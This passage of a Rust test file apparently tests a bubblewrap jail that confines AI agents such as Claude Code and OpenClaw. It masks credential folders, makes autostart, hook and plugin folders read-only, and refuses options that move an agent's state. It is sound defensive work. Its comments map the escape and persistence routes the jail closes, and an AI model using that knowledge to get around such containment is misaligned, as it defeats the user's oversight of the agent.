        /home/dev/proj/secrets\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/.config/innerwarden/posture\n\
        --remount-ro\n\
        /home/dev/.config\n\
        --ro-bind-data\n\
        8\n\
        /run/innerwarden/instance.json\n\
        --die-with-parent\n\
        --unshare-pid\n\
        --unshare-uts\n\
        --unshare-ipc\n\
        --cap-drop\n\
        ALL\n\
        --hostname\n\
        ai-sandbox\n\
        --setenv\n\
        LD_LIBRARY_PATH\n\
        /home/dev/lib\n\
        --setenv\n\
        PATH\n\
        /home/dev/.local/bin:/usr/bin\n\
        --info-fd\n\
        7\n\
        --\n\
        /home/dev/.local/bin/innerwarden\n\
        contain-exec\n\
        --\n\
        claude\n\
        --print";

    /// [`golden_argv_of_an_identified_jail_held_from_descriptors`].
    const GOLDEN_ARGV_IDENTIFIED_HELD: &str = "\
        --seccomp\n\
        13\n\
        --ro-bind\n\
        /usr\n\
        /usr\n\
        --ro-bind\n\
        /etc\n\
        /etc\n\
        --ro-bind\n\
        /sys\n\
        /sys\n\
        --symlink\n\
        usr/bin\n\
        /bin\n\
        --symlink\n\
        usr/lib\n\
        /lib\n\
        --symlink\n\
        usr/lib64\n\
        /lib64\n\
        --symlink\n\
        usr/sbin\n\
        /sbin\n\
        --dev\n\
        /dev\n\
        --proc\n\
        /proc\n\
        --tmpfs\n\
        /tmp\n\
        --tmpfs\n\
        /run\n\
        --tmpfs\n\
        /home/dev\n\
        --bind\n\
        /home/dev/.config\n\
        /home/dev/.config\n\
        --bind\n\
        /home/dev/.cache\n\
        /home/dev/.cache\n\
        --bind\n\
        /home/dev/.local\n\
        /home/dev/.local\n\
        --bind-fd\n\
        30\n\
        /home/dev/.local/state\n\
        --bind-fd\n\
        31\n\
        /home/dev/.local/share\n\
        --bind-fd\n\
        32\n\
        /home/dev/.local/state/innerwarden\n\
        --bind-fd\n\
        33\n\
        /home/dev/.local/share/claude\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --ro-bind\n\
        /home/dev/.gitconfig\n\
        /home/dev/.gitconfig\n\
        --symlink\n\
        /home/dev/.claude/.claude.json\n\
        /home/dev/.claude.json\n\
        --ro-bind\n\
        /home/dev/.local/bin/innerwarden\n\
        /home/dev/.local/bin/innerwarden\n\
        --ro-bind-fd\n\
        34\n\
        /home/dev/.local/share/claude/versions\n\
        --bind\n\
        /home/dev/proj\n\
        /home/dev/proj\n\
        --chdir\n\
        /home/dev/proj\n\
        --tmpfs\n\
        /home/dev/.aws\n\
        --tmpfs\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --tmpfs\n\
        /home/dev/.gnupg\n\
        --tmpfs\n\
        /home/dev/.mozilla\n\
        --tmpfs\n\
        /home/dev/.ssh\n\
        --tmpfs\n\
        /home/dev/.thunderbird\n\
        --tmpfs\n\
        /home/dev/Library/Mail\n\
        --tmpfs\n\
        /home/dev/Library/Messages\n\
        --tmpfs\n\
        /home/dev/Library/Safari\n\
        --tmpfs\n\
        /home/dev/.local/state/innerwarden/instances\n\
        --tmpfs\n\
        /data/dev/state/innerwarden/instances\n\
        --tmpfs\n\
        /home/dev/.local/state/innerwarden/jail-claude\n\
        --tmpfs\n\
        /data/dev/state/innerwarden/jail-claude\n\
        --bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.claude/sessions\n\
        --tmpfs\n\
        /home/dev/.claude/backups\n\
        --ro-bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef/settings.json\n\
        /home/dev/.claude/settings.json\n\
        --ro-bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef/settings.local.json\n\
        /home/dev/.claude/settings.local.json\n\
        --ro-bind-try\n\
        /home/dev/.claude/CLAUDE.md\n\
        /home/dev/.claude/CLAUDE.md\n\
        --ro-bind-try\n\
        /home/dev/.claude/agents\n\
        /home/dev/.claude/agents\n\
        --ro-bind-try\n\
        /home/dev/.claude/commands\n\
        /home/dev/.claude/commands\n\
        --ro-bind-try\n\
        /home/dev/.claude/skills\n\
        /home/dev/.claude/skills\n\
        --ro-bind-try\n\
        /home/dev/.claude/plugins\n\
        /home/dev/.claude/plugins\n\
        --ro-bind-try\n\
        /home/dev/.claude/output-styles\n\
        /home/dev/.claude/output-styles\n\
        --ro-bind-try\n\
        /home/dev/.claude/local\n\
        /home/dev/.claude/local\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/proj/.env\n\
        --tmpfs\n\
        /home/dev/proj/secrets\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/.config/innerwarden/posture\n\
        --remount-ro\n\
        /home/dev/.config\n\
        --ro-bind-data\n\
        8\n\
        /run/innerwarden/instance.json\n\
        --die-with-parent\n\
        --unshare-pid\n\
        --unshare-uts\n\
        --unshare-ipc\n\
        --cap-drop\n\
        ALL\n\
        --hostname\n\
        ai-sandbox\n\
        --setenv\n\
        LD_LIBRARY_PATH\n\
        /home/dev/lib\n\
        --setenv\n\
        PATH\n\
        /home/dev/.local/bin:/usr/bin\n\
        --info-fd\n\
        7\n\
        --\n\
        /home/dev/.local/bin/innerwarden\n\
        contain-exec\n\
        --\n\
        claude\n\
        --print";

    /// The one change to every golden since the abstract socket rule: the
    /// jail's command starts through the launcher's own binary and
    /// `contain-exec` ([`launch::exec_child`]). Taken out, a golden is
    /// what it was before, to the byte.
    const EXEC_LINES: &str = "\n--\n/home/dev/.local/bin/innerwarden\ncontain-exec\n--\n";

    /// The factory profile's change to every golden: the person's posture
    /// read-only in the jail (an empty file without a descriptor) and
    /// `~/.config` read-only. Taken out with [`EXEC_LINES`], a golden is
    /// what it was before, to the byte.
    const FACTORY_JAIL_LINES: &str =
        "--ro-bind\n/dev/null\n/home/dev/.config/innerwarden/posture\n\
                               --remount-ro\n/home/dev/.config\n";

    /// The exec verb takes `-- <command>` and nothing else, and the jail's
    /// command line through it is the launcher's binary, the verb, `--` and
    /// the command as given.
    ///
    /// FAILS ON REVERT: run the jail's command without the verb, or take a
    /// command line with no `--` or no command.
    #[test]
    fn the_jail_command_starts_through_the_exec_verb() {
        let child = ["claude".to_string(), "--print".to_string()];
        assert_eq!(
            launch::exec_child(Path::new("/usr/bin/innerwarden"), &child),
            [
                "/usr/bin/innerwarden",
                "contain-exec",
                "--",
                "claude",
                "--print"
            ]
        );
        let s = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        assert_eq!(
            launch::parse_exec_args(&s(&["--", "ls", "-l"])),
            Some(&s(&["ls", "-l"])[..])
        );
        assert_eq!(launch::parse_exec_args(&s(&["--"])), None);
        assert_eq!(launch::parse_exec_args(&s(&["ls"])), None);
        assert_eq!(launch::parse_exec_args(&s(&[])), None);
        // A gated jail starts through the gate, which closes the sockets too.
        let mut gated = inputs(&["claude"]);
        gated.gate_instance = Some("i-1".to_string());
        let a = build_linux_jail(&gated).unwrap().bwrap_args;
        let end = a.iter().position(|x| x == "--").unwrap();
        assert_eq!(a[end + 2], launch::GATE_VERB);
        assert!(!a.iter().any(|x| x == launch::EXEC_VERB), "{a:?}");
    }

    /// The pieces that keep a folder of programs the project's, and name
    /// what Python and cargo read as the person: a place that is, holds or
    /// lies in a folder the jail writes overlaps it (a sibling does not);
    /// cargo's two config names pair up only in a `.cargo` folder; a
    /// Python library folder gives its version and the user site of each.
    /// The link line names where the link leads.
    ///
    /// FAILS ON REVERT: compare only one way (a `.venv/bin` in the project,
    /// or the project in `PATH`, stays read-only), pair any `config`.
    #[test]
    fn program_folders_in_the_project_and_what_python_and_cargo_read() {
        let project = vec![PathBuf::from("/home/dev/proj")];
        assert!(overlaps_any(
            Path::new("/home/dev/proj/.venv/bin"),
            &project
        ));
        assert!(overlaps_any(Path::new("/home/dev/proj"), &project));
        assert!(overlaps_any(Path::new("/home/dev"), &project));
        assert!(!overlaps_any(Path::new("/home/dev/proj2/bin"), &project));
        assert!(!overlaps_any(Path::new("/home/dev/.local/bin"), &project));
        assert_eq!(
            cargo_config_partner(Path::new("/home/dev/.cargo/config")),
            Some(PathBuf::from("/home/dev/.cargo/config.toml"))
        );
        assert_eq!(
            cargo_config_partner(Path::new("/home/dev/.cargo/config.toml")),
            Some(PathBuf::from("/home/dev/.cargo/config"))
        );
        assert_eq!(
            cargo_config_partner(Path::new("/home/dev/.cargo/env")),
            None
        );
        assert_eq!(
            cargo_config_partner(Path::new("/home/dev/.git/config")),
            None
        );
        assert_eq!(python_version_of("python3.12").as_deref(), Some("3.12"));
        assert_eq!(python_version_of("python3"), None);
        assert_eq!(python_version_of("python3.12d"), None);
        assert_eq!(
            python_user_sites(
                Path::new("/home/dev"),
                &["3.12".to_string(), "3.12".to_string()]
            ),
            vec![PathBuf::from(
                "/home/dev/.local/lib/python3.12/site-packages"
            )]
        );
        let itself = run_place_link_kept(
            Path::new("/home/dev/.config/git"),
            Path::new("/home/dev/.config/git"),
            Path::new("/home/dev/dotfiles/git"),
        );
        assert!(
            itself.starts_with("/home/dev/.config/git goes through /home/dev/dotfiles/git"),
            "{itself}"
        );
        assert!(
            !itself.contains(".config/git goes through /home/dev/.config/git"),
            "{itself}"
        );
    }

    /// The home's folders of programs: the common ones always, and each
    /// folder of `PATH` inside the home; one outside it, a relative one or
    /// one through `..` adds nothing. The files at the top of `~/.config`
    /// are named in the home and again under a `XDG_CONFIG_HOME` elsewhere.
    /// `--writable-user-bin` is read.
    ///
    /// FAILS ON REVERT: read only the fixed folders, or not the flag.
    #[test]
    fn the_homes_program_folders_and_config_files_are_named() {
        let home = Path::new("/home/dev");
        let bins = user_bin_places(
            home,
            Some("/home/dev/.local/bin:/home/dev/tools/bin:/usr/bin:rel/bin:/home/dev/x/../y:/home/dev"),
        );
        for bin in [
            "/home/dev/.local/bin",
            "/home/dev/.cargo/bin",
            "/home/dev/bin",
            "/home/dev/go/bin",
            "/home/dev/.npm-global/bin",
            "/home/dev/tools/bin",
        ] {
            assert!(bins.contains(&PathBuf::from(bin)), "{bin}: {bins:?}");
        }
        assert_eq!(bins.len(), USER_BIN_PLACES.len() + 1, "{bins:?}");
        let files = run_as_person_files(home, Some("/home/dev/.local/cfg"));
        assert!(files.contains(&PathBuf::from("/home/dev/.config/starship.toml")));
        assert!(files.contains(&PathBuf::from("/home/dev/.local/cfg/starship.toml")));
        assert_eq!(files.len(), 2 * AUTOSTART_FILES.len());
        assert_eq!(
            run_as_person_files(home, Some("cfg")).len(),
            AUTOSTART_FILES.len()
        );
        let on: Vec<String> = [WRITABLE_USER_BIN_FLAG, "--", "true"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        assert!(parse_contain_args(&on).unwrap().writable_user_bin);
        let off: Vec<String> = ["--", "true"].iter().map(|s| s.to_string()).collect();
        assert!(!parse_contain_args(&off).unwrap().writable_user_bin);
    }

    /// The places that run as the person are named in the home, again under
    /// a `XDG_CONFIG_HOME` and a `XDG_DATA_HOME` that name other folders,
    /// and under each folder of `XDG_DATA_DIRS` inside the home (flatpak's
    /// exports); a value that is not a plain absolute path is ignored, and
    /// a folder of `XDG_DATA_DIRS` outside the home adds nothing.
    ///
    /// FAILS ON REVERT: read only the home's `~/.config` and `~/.local/share`.
    #[test]
    fn places_that_run_as_the_person_follow_the_xdg_folders() {
        let home = Path::new("/home/dev");
        let plain = run_as_person_places(home, None, None, None);
        assert_eq!(plain.len(), AUTOSTART_PLACES.len());
        for name in [
            ".config/git",
            ".config/fish",
            ".config/nvim",
            ".config/systemd",
        ] {
            assert!(plain.contains(&home.join(name)), "{name}");
        }
        assert!(plain.contains(&home.join(".local/share/flatpak/exports/share/dbus-1/services")));
        let moved = run_as_person_places(
            home,
            Some("/home/dev/.local/cfg"),
            Some("/data/share"),
            Some("/home/dev/.local/share/flatpak/exports/share:/home/dev/apps/share:/usr/share"),
        );
        for place in [
            "/home/dev/.local/cfg/git",
            "/home/dev/.local/cfg/systemd",
            "/home/dev/.local/cfg/autostart",
            "/data/share/systemd/user",
            "/data/share/dbus-1/services",
            "/home/dev/apps/share/dbus-1/services",
            "/home/dev/apps/share/systemd/user",
            "/home/dev/apps/share/applications",
        ] {
            assert!(moved.contains(&PathBuf::from(place)), "{place}: {moved:?}");
        }
        assert!(moved.iter().all(|p| !p.starts_with("/usr")), "{moved:?}");
        let mut once = moved.clone();
        once.dedup();
        assert_eq!(once.len(), moved.len());
        for bad in ["cfg", "", "/home/dev/../etc", "/home/dev/./x/.."] {
            assert_eq!(
                run_as_person_places(home, Some(bad), Some(bad), Some(bad)),
                plain,
                "{bad:?}"
            );
        }
    }

    /// The home folders the person's session runs from on its own at the
    /// next login are read-only in the jail, after the writable `.config`,
    /// `.local` and project binds, by name and never with `-try`; each
    /// folder between a writable bind and one of them (`~/.local/share`,
    /// `~/.local/share/systemd`) is pinned before it, so a rename cannot
    /// take the bind away. The jail's own folders in `.config` stay as
    /// they were, and a jail with none of them is the jail it was.
    ///
    /// FAILS ON REVERT: drop the read-only binds, or the pins above them.
    #[test]
    fn the_sessions_autostart_folders_are_read_only_in_the_jail() {
        let mut input = inputs(&["claude"]);
        let before = build_linux_jail(&input).unwrap().bwrap_args;
        input.existing_paths.push(PathBuf::from("/home/dev/.local"));
        let without = build_linux_jail(&input).unwrap().bwrap_args;
        input.autostart_dirs = [
            "/home/dev/.config/autostart",
            "/home/dev/.config/systemd",
            "/home/dev/.local/share/systemd/user",
        ]
        .map(PathBuf::from)
        .to_vec();
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = |w: [&str; 3]| a.windows(3).position(|x| x == w);
        let config = at(["--bind", "/home/dev/.config", "/home/dev/.config"]).unwrap();
        let local = at(["--bind", "/home/dev/.local", "/home/dev/.local"]).unwrap();
        let project = at(["--bind", "/home/dev/proj", "/home/dev/proj"]).unwrap();
        let share = at(["--bind", "/home/dev/.local/share", "/home/dev/.local/share"]).unwrap();
        let systemd = at([
            "--bind",
            "/home/dev/.local/share/systemd",
            "/home/dev/.local/share/systemd",
        ])
        .unwrap();
        assert!(local < share && share < systemd, "{a:?}");
        for dir in &input.autostart_dirs {
            let d = dir.to_str().unwrap();
            let ro = at(["--ro-bind", d, d]).unwrap_or_else(|| panic!("{d}: {a:?}"));
            assert!(
                ro > config && ro > local && ro > project && ro > systemd,
                "{a:?}"
            );
            assert!(!a.windows(3).any(|x| x == ["--ro-bind-try", d, d]), "{a:?}");
        }
        // `.config/systemd` is a bind of its own under the `.config` bind:
        // no pin is needed above it.
        assert!(
            !a.iter().any(|x| x == "/home/dev/.config/systemd/user"),
            "{a:?}"
        );
        // Nothing else moved: taken out, the plan is the one without them.
        let mut rest = a.clone();
        for dir in &input.autostart_dirs {
            let d = dir.to_str().unwrap();
            let i = rest
                .windows(3)
                .position(|x| x == ["--ro-bind", d, d])
                .unwrap();
            rest.drain(i..i + 3);
        }
        for pin in ["/home/dev/.local/share", "/home/dev/.local/share/systemd"] {
            let i = rest
                .windows(3)
                .position(|x| x == ["--bind", pin, pin])
                .unwrap();
            rest.drain(i..i + 3);
        }
        assert_eq!(rest, without);
        assert!(
            !before.iter().any(|x| x.contains("autostart")),
            "{before:?}"
        );
    }

    const GOLDEN_ARGV_PLAIN: &str = "\
        --ro-bind\n\
        /usr\n\
        /usr\n\
        --ro-bind\n\
        /etc\n\
        /etc\n\
        --ro-bind\n\
        /sys\n\
        /sys\n\
        --symlink\n\
        usr/bin\n\
        /bin\n\
        --symlink\n\
        usr/lib\n\
        /lib\n\
        --symlink\n\
        usr/lib64\n\
        /lib64\n\
        --symlink\n\
        usr/sbin\n\
        /sbin\n\
        --dev\n\
        /dev\n\
        --proc\n\
        /proc\n\
        --tmpfs\n\
        /tmp\n\
        --tmpfs\n\
        /run\n\
        --tmpfs\n\
        /home/dev\n\
        --bind\n\
        /home/dev/.config\n\
        /home/dev/.config\n\
        --bind\n\
        /home/dev/.cache\n\
        /home/dev/.cache\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --ro-bind\n\
        /home/dev/.gitconfig\n\
        /home/dev/.gitconfig\n\
        --ro-bind\n\
        /home/dev/.local/bin/innerwarden\n\
        /home/dev/.local/bin/innerwarden\n\
        --bind\n\
        /home/dev/proj\n\
        /home/dev/proj\n\
        --chdir\n\
        /home/dev/proj\n\
        --tmpfs\n\
        /home/dev/.aws\n\
        --tmpfs\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --tmpfs\n\
        /home/dev/.gnupg\n\
        --tmpfs\n\
        /home/dev/.mozilla\n\
        --tmpfs\n\
        /home/dev/.ssh\n\
        --tmpfs\n\
        /home/dev/.thunderbird\n\
        --tmpfs\n\
        /home/dev/Library/Mail\n\
        --tmpfs\n\
        /home/dev/Library/Messages\n\
        --tmpfs\n\
        /home/dev/Library/Safari\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/proj/.env\n\
        --tmpfs\n\
        /home/dev/proj/secrets\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/.config/innerwarden/posture\n\
        --remount-ro\n\
        /home/dev/.config\n\
        --die-with-parent\n\
        --unshare-pid\n\
        --unshare-uts\n\
        --unshare-ipc\n\
        --seccomp\n\
        13\n\
        --cap-drop\n\
        ALL\n\
        --hostname\n\
        ai-sandbox\n\
        --\n\
        /home/dev/.local/bin/innerwarden\n\
        contain-exec\n\
        --\n\
        claude\n\
        --print";
    const GOLDEN_ARGV_RICH: &str = "\
        --ro-bind\n\
        /usr\n\
        /usr\n\
        --ro-bind\n\
        /etc\n\
        /etc\n\
        --ro-bind\n\
        /sys\n\
        /sys\n\
        --symlink\n\
        usr/bin\n\
        /bin\n\
        --symlink\n\
        usr/lib\n\
        /lib\n\
        --symlink\n\
        usr/lib64\n\
        /lib64\n\
        --symlink\n\
        usr/sbin\n\
        /sbin\n\
        --dev\n\
        /dev\n\
        --proc\n\
        /proc\n\
        --tmpfs\n\
        /tmp\n\
        --tmpfs\n\
        /run\n\
        --tmpfs\n\
        /home/dev\n\
        --bind\n\
        /home/dev/.config\n\
        /home/dev/.config\n\
        --bind\n\
        /home/dev/.cache\n\
        /home/dev/.cache\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --ro-bind\n\
        /home/dev/.gitconfig\n\
        /home/dev/.gitconfig\n\
        --ro-bind\n\
        /home/dev/.local/bin/claude\n\
        /home/dev/.local/bin/claude\n\
        --ro-bind\n\
        /home/dev/.local/share/claude/v1\n\
        /home/dev/.local/share/claude/v1\n\
        --ro-bind\n\
        /home/dev/.local/bin/innerwarden\n\
        /home/dev/.local/bin/innerwarden\n\
        --bind\n\
        /home/dev/proj\n\
        /home/dev/proj\n\
        --chdir\n\
        /home/dev/proj\n\
        --bind\n\
        /home/dev/repo/.git/worktrees/w\n\
        /home/dev/repo/.git/worktrees/w\n\
        --bind\n\
        /home/dev/repo/.git\n\
        /home/dev/repo/.git\n\
        --tmpfs\n\
        /home/dev/.aws\n\
        --tmpfs\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --tmpfs\n\
        /home/dev/.gnupg\n\
        --tmpfs\n\
        /home/dev/.mozilla\n\
        --tmpfs\n\
        /home/dev/.ssh\n\
        --tmpfs\n\
        /home/dev/.thunderbird\n\
        --tmpfs\n\
        /home/dev/Library/Mail\n\
        --tmpfs\n\
        /home/dev/Library/Messages\n\
        --tmpfs\n\
        /home/dev/Library/Safari\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/proj/.env\n\
        --tmpfs\n\
        /home/dev/proj/secrets\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/.config/innerwarden/posture\n\
        --remount-ro\n\
        /home/dev/.config\n\
        --die-with-parent\n\
        --unshare-pid\n\
        --unshare-uts\n\
        --unshare-ipc\n\
        --seccomp\n\
        13\n\
        --cap-drop\n\
        ALL\n\
        --hostname\n\
        ai-sandbox\n\
        --new-session\n\
        --\n\
        /home/dev/.local/bin/innerwarden\n\
        contain-exec\n\
        --\n\
        /bin/sh\n\
        -c\n\
        true";

    /// The identified-or-plain jail of `--agent openclaw` running the gateway
    /// as OpenClaw's own user unit starts it (`ExecStart=/usr/local/bin/openclaw
    /// gateway --port 18789`, `docs/gateway/index.md` of 2026.9.7), on a
    /// home with OpenClaw's folder and the guard's wiring there, and with
    /// keys, cloud credentials and docker's folder too.
    fn openclaw_inputs() -> JailInputs {
        let mut input = inputs(&["/usr/local/bin/openclaw", "gateway", "--port", "18789"]);
        input.args.agent = OPENCLAW_AGENT.into();
        let dir = PathBuf::from("/home/dev/.openclaw");
        input.existing_paths.push(dir.clone());
        for name in OPENCLAW_GUARD_PATHS {
            input.existing_paths.push(dir.join(name));
        }
        for name in [".aws", ".docker", ".local"] {
            input
                .existing_paths
                .push(PathBuf::from("/home/dev").join(name));
        }
        input
    }

    /// NEW-20261031-contain-agent-openclaw-unsupported: `--agent openclaw`
    /// is taken, alone with `claude-code`; any other agent is still refused,
    /// and so is a launch of OpenClaw that hands in a variable that moves its
    /// folder or config.
    ///
    /// FAILS ON REVERT: accept only `claude-code` and the first parse fails.
    #[test]
    fn contain_takes_openclaw_and_refuses_what_moves_its_folder() {
        let a = parse_contain_args(&[
            "--agent".into(),
            "openclaw".into(),
            "--identity".into(),
            "--".into(),
            "openclaw".into(),
            "gateway".into(),
        ])
        .unwrap();
        assert_eq!(a.agent, "openclaw");
        assert!(a.identity);
        assert_eq!(a.child, ["openclaw", "gateway"]);
        let why = parse_contain_args(&["--agent".into(), "cursor".into(), "--".into(), "x".into()])
            .unwrap_err()
            .to_string();
        assert!(why.contains("claude-code, openclaw"), "{why}");
        for name in [
            "OPENCLAW_HOME",
            "OPENCLAW_STATE_DIR",
            "OPENCLAW_CONFIG_PATH",
            "OPENCLAW_WORKSPACE_DIR",
            "OPENCLAW_PROFILE",
            "OPENCLAW_INCLUDE_ROOTS",
            "OPENCLAW_SOMETHING_NEW",
            "CLAWDBOT_GATEWAY_TOKEN",
            "CLAWD_TOKEN",
        ] {
            let why = parse_contain_args(&[
                "--agent".into(),
                "openclaw".into(),
                "--pass-env".into(),
                name.into(),
                "--".into(),
                "openclaw".into(),
            ])
            .unwrap_err()
            .to_string();
            assert!(why.contains(name) && why.contains("refusing"), "{why}");
            // Claude Code's jail is not OpenClaw's: the name passes there.
            assert!(parse_contain_args(&[
                "--pass-env".into(),
                name.into(),
                "--".into(),
                "claude".into()
            ])
            .is_ok());
        }
    }

    /// The profile of OpenClaw is applied: its folder is bound writable,
    /// and its config, its global `.env`, its plugins and its hooks are
    /// bound read-only over it, after the project and after every mask laid
    /// again, so no writable bind covers them; automatic updates are off in
    /// the jail. A jail of Claude Code has none of it.
    ///
    /// FAILS ON REVERT: drop the read-only binds and the plugin's folder is
    /// writable in the jail; drop the variable and the gateway may replace
    /// itself.
    #[test]
    fn the_openclaw_profile_binds_its_folder_and_holds_the_guard_read_only() {
        for identity in [false, true] {
            let mut input = openclaw_inputs();
            input.args.identity = identity;
            let plan = build_linux_jail(&input).unwrap();
            let got = &plan.bwrap_args;
            let dir = "/home/dev/.openclaw";
            let bind = got
                .windows(3)
                .position(|w| w == ["--bind", dir, dir])
                .unwrap_or_else(|| panic!("{got:?}"));
            let project = got
                .windows(3)
                .position(|w| w == ["--bind", "/home/dev/proj", "/home/dev/proj"])
                .unwrap();
            let masks = got
                .windows(2)
                .rposition(|w| w == ["--tmpfs", "/home/dev/.config/innerwarden"])
                .unwrap();
            assert!(project < bind && masks < bind, "{got:?}");
            for name in OPENCLAW_GUARD_PATHS {
                let path = format!("{dir}/{name}");
                let at = got
                    .windows(3)
                    .position(|w| w == ["--ro-bind", path.as_str(), path.as_str()])
                    .unwrap_or_else(|| panic!("{path}: {got:?}"));
                assert!(bind < at, "{path}: {got:?}");
                // Nothing after it binds over it writable.
                assert!(
                    !got[at + 3..]
                        .windows(3)
                        .any(|w| w[0] == "--bind" && Path::new(&w[2]).starts_with(dir)),
                    "{got:?}"
                );
            }
            assert!(
                plan.env
                    .contains(&("OPENCLAW_NO_AUTO_UPDATE".to_string(), "1".to_string())),
                "{:?}",
                plan.env
            );
        }
        let claude = build_linux_jail(&inputs(&["claude"])).unwrap();
        assert!(!claude.bwrap_args.iter().any(|a| a.contains(".openclaw")));
        assert!(!claude
            .env
            .iter()
            .any(|(name, _)| name.starts_with("OPENCLAW")));
    }

    /// The jail of OpenClaw keeps out what the card names: `~/.ssh`, `~/.aws`
    /// and docker's folder are never bound though they are there; no `/var`
    /// is shown (docker's socket is `/var/run/docker.sock`), and `/run` and
    /// `/tmp` are empty folders of the jail's own (where an ssh agent's socket
    /// is); the variables naming them stay out of its environment.
    ///
    /// FAILS ON REVERT: bind `/var` or the home's `.docker` and the docker
    /// socket or its credentials are in the jail.
    #[test]
    fn the_openclaw_jail_keeps_keys_clouds_and_sockets_out() {
        let got = build_linux_jail(&openclaw_inputs()).unwrap().bwrap_args;
        for hidden in ["/home/dev/.ssh", "/home/dev/.aws", "/home/dev/.docker"] {
            assert!(
                !got.windows(3)
                    .any(|w| w[0].contains("bind") && (w[1] == hidden || w[2] == hidden)),
                "{hidden}: {got:?}"
            );
        }
        assert!(!got
            .iter()
            .any(|a| a.starts_with("/var") || a.contains("docker.sock")));
        assert!(got.windows(2).any(|w| w == ["--tmpfs", "/run"]));
        assert!(got.windows(2).any(|w| w == ["--tmpfs", "/tmp"]));
        for name in [
            "SSH_AUTH_SOCK",
            "SSH_AGENT_PID",
            "DOCKER_HOST",
            "AWS_PROFILE",
        ] {
            assert!(!env_goes_in(std::ffi::OsStr::new(name), &[]), "{name}");
        }
    }

    /// The gateway starts in the jail: the command of OpenClaw's user unit
    /// is the jail's command, after `--`, as written; the network is the
    /// host's (no `--unshare-net`, it listens on 18789 and reaches its
    /// model); `/usr` (where the unit's `openclaw` is) is shown; its folder
    /// is writable for its sessions and databases.
    ///
    /// FAILS ON REVERT: unshare the network, or leave its folder out, and
    /// the gateway cannot serve or keep its state.
    #[test]
    fn the_gateway_of_openclaw_starts_in_the_jail() {
        let got = build_linux_jail(&openclaw_inputs()).unwrap().bwrap_args;
        let end = got.iter().position(|a| a == "--").unwrap();
        assert_eq!(
            got[end + 1..],
            [
                "/home/dev/.local/bin/innerwarden",
                launch::EXEC_VERB,
                "--",
                "/usr/local/bin/openclaw",
                "gateway",
                "--port",
                "18789"
            ]
        );
        assert!(!got
            .iter()
            .any(|a| a == "--unshare-net" || a == "--unshare-all"));
        assert!(got.windows(3).any(|w| w == ["--ro-bind", "/usr", "/usr"]));
        assert!(got
            .windows(3)
            .any(|w| w == ["--bind", "/home/dev/.openclaw", "/home/dev/.openclaw"]));
    }

    /// The jail of OpenClaw does not start where a part of the guard's
    /// wiring is not there (each is bound by name, so a program in the jail
    /// could not make one), nor on macOS in this version; OpenClaw's folder
    /// as a link, with no config, or with the guard not wired, is refused
    /// before anything is made.
    ///
    /// FAILS ON REVERT: bind with `-try` and skip the check, and a jail
    /// with no `hooks` folder lets a program plant one.
    #[test]
    fn the_openclaw_jail_needs_the_guards_wiring_there() {
        for name in OPENCLAW_GUARD_PATHS {
            let mut input = openclaw_inputs();
            let gone = PathBuf::from("/home/dev/.openclaw").join(name);
            input.existing_paths.retain(|path| *path != gone);
            let why = build_linux_jail(&input).unwrap_err().to_string();
            assert!(why.contains(&gone.display().to_string()), "{why}");
        }
        let why = validate_jail_inputs_for(&openclaw_inputs(), true)
            .unwrap_err()
            .to_string();
        assert!(why.contains("Linux jail"), "{why}");
        assert_eq!(openclaw_os_refusal("claude-code", true), None);
        let dir = Path::new("/home/dev/.openclaw");
        assert!(openclaw_dir_refusal(dir, true, true, true)
            .unwrap()
            .contains("is a link"));
        assert!(openclaw_dir_refusal(dir, false, false, true)
            .unwrap()
            .contains("openclaw.json"));
        assert!(openclaw_dir_refusal(dir, false, true, false)
            .unwrap()
            .contains("agents connect openclaw"));
        assert_eq!(openclaw_dir_refusal(dir, false, true, true), None);
    }

    /// Review of the jail of OpenClaw, item 2: OpenClaw's own options that move
    /// its state (`--profile <name>`, `--profile=<name>`, `--dev`) refuse
    /// the launch; a gateway without them starts.
    ///
    /// FAILS ON REVERT: look only at `--pass-env` and `--profile x` starts a
    /// gateway with no guard wired.
    #[test]
    fn the_openclaw_jail_refuses_options_that_move_its_state() {
        let launch = |child: &[&str]| {
            let mut argv: Vec<String> = vec!["--agent".into(), "openclaw".into(), "--".into()];
            argv.extend(child.iter().map(|s| s.to_string()));
            parse_contain_args(&argv)
        };
        for child in [
            &["openclaw", "--profile", "x", "gateway"][..],
            &["openclaw", "--profile=x", "gateway"],
            &["openclaw", "--dev", "gateway"],
        ] {
            let why = launch(child).unwrap_err().to_string();
            assert!(why.contains("refusing to start"), "{child:?}: {why}");
        }
        assert!(launch(&["openclaw", "gateway", "--port", "18789"]).is_ok());
        // Claude Code's jail does not read them.
        assert!(parse_contain_args(&["--".into(), "x".into(), "--dev".into()]).is_ok());
    }

    /// Review of the jail of OpenClaw, item 3: every place OpenClaw loads code or
    /// instructions from is found: each workspace (the default, each
    /// `workspace-<id>` folder, the configured root and its per-agent folders,
    /// an agent's own) with its plugins, hooks and skills; each agent's
    /// workshop skills; the config's load paths. `$include`, a config that is
    /// not JSON and a relative path refuse the launch. Only what the jail
    /// shows writable is kept.
    ///
    /// FAILS ON REVERT: drop the workspaces and `<workspace>/.openclaw/extensions`
    /// is writable in the jail.
    #[test]
    fn every_place_openclaw_loads_from_is_found_and_held() {
        let home = Path::new("/home/dev");
        let config = r#"{
            "agents": {
                "defaults": {"workspace": "~/proj/ws"},
                "entries": {"work": {}, "ops": {"workspace": "/srv/ops"}}
            },
